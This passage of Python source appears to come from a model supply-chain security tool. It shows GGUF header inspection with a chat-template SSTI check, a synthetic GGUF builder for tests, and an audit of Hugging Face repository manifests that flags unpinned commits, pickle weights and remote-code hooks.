                f"Embedded GGUF tokenizer.chat_template failed SSTI scan ({len(template_scan.findings)} finding(s))"
            )

    return GGUFInspectionResult(
        valid=len(errors) == 0,
        file_sha256=file_sha,
        version=version,
        tensor_count=tensor_count,
        metadata_kv_count=kv_count,
        metadata=metadata,
        chat_template_scan=template_scan,
        errors=tuple(errors),
    )


def build_synthetic_gguf(
    metadata: dict[str, str | int],
    tensor_count: int = 0,
    version: int = 3,
) -> bytes:
    """Build a minimal spec-compliant GGUF v3 binary header buffer for testing and Lab O."""
    out = bytearray()
    out.extend(b"GGUF")
    out.extend(struct.pack("<IQQ", version, tensor_count, len(metadata)))
    for key, val in metadata.items():
        kb = key.encode("utf-8")
        out.extend(struct.pack("<Q", len(kb)))
        out.extend(kb)
        if isinstance(val, str):
            vb = val.encode("utf-8")
            out.extend(struct.pack("<IQ", GGUF_TYPE_STRING, len(vb)))
            out.extend(vb)
        elif isinstance(val, int):
            out.extend(struct.pack("<II", GGUF_TYPE_UINT32, val))
        else:
            raise TypeError(f"Unsupported synthetic GGUF metadata type for {key}: {type(val)}")
    return bytes(out)


@dataclass(frozen=True)
class HFRepoAuditResult:
    """Risk assessment of a Hugging Face model repository manifest before download/load."""

    repo_id: str
    commit_sha: str
    pinned_immutable_commit: bool
    has_pickle_weights: bool
    has_safetensors_weights: bool
    python_files: tuple[str, ...]
    auto_map_entries: dict[str, str]
    requires_trust_remote_code: bool
    verdict: str  # PASS, REVIEW_REQUIRED, REJECT
    reasons: tuple[str, ...]


def scan_hf_repo_manifest(
    repo_id: str,
    commit_sha: str,
    file_list: list[str],
    config_json: dict[str, Any],
    allow_pickle: bool = False,
    allow_remote_code: bool = False,
) -> HFRepoAuditResult:
    """Audit a model repository file inventory and config.json before permitting load."""
    pinned = bool(re.fullmatch(r"[0-9a-f]{40}", commit_sha))
    pickle_files = [
        f for f in file_list if f.lower().endswith((".bin", ".pt", ".pth", ".ckpt", ".pkl"))
    ]
    safetensors_files = [f for f in file_list if f.lower().endswith(".safetensors")]
    py_files = tuple(sorted(f for f in file_list if f.lower().endswith(".py")))
    auto_map = config_json.get("auto_map")
    auto_map_dict: dict[str, str] = (
        {str(k): str(v) for k, v in auto_map.items()}
        if isinstance(auto_map, dict)
        else {}
    )
    requires_trc = bool(auto_map_dict) or len(py_files) > 0

    reasons: list[str] = []
    if not pinned:
        reasons.append(
            f"Revision {commit_sha!r} is mutable (must pin full 40-char Git commit SHA)"
        )
    if pickle_files and not allow_pickle:
        if safetensors_files:
            reasons.append(
                f"Repository contains legacy pickle weights ({len(pickle_files)} file(s)); ignore_patterns must exclude them"
            )
        else:
            reasons.append(
                f"Repository provides ONLY unsafe pickle weights ({len(pickle_files)} file(s)) and no safetensors"
            )
    if requires_trc and not allow_remote_code:
        reasons.append(
            f"Repository triggers trust_remote_code=True via {len(py_files)} Python file(s) and {len(auto_map_dict)} auto_map hook(s)"
        )

    hard_reject = (
        not pinned
        or (bool(pickle_files) and not safetensors_files and not allow_pickle)
        or (requires_trc and not allow_remote_code)
    )
    if hard_reject:
        verdict = "REJECT"
    elif reasons:
        verdict = "REVIEW_REQUIRED"
    else:
        verdict = "PASS"

    return HFRepoAuditResult(
        repo_id=repo_id,
        commit_sha=commit_sha,
        pinned_immutable_commit=pinned,
        has_pickle_weights=bool(pickle_files),
        has_safetensors_weights=bool(safetensors_files),
        python_files=py_files,
        auto_map_entries=auto_map_dict,
        requires_trust_remote_code=requires_trc,
        verdict=verdict,
        reasons=tuple(reasons),
    )
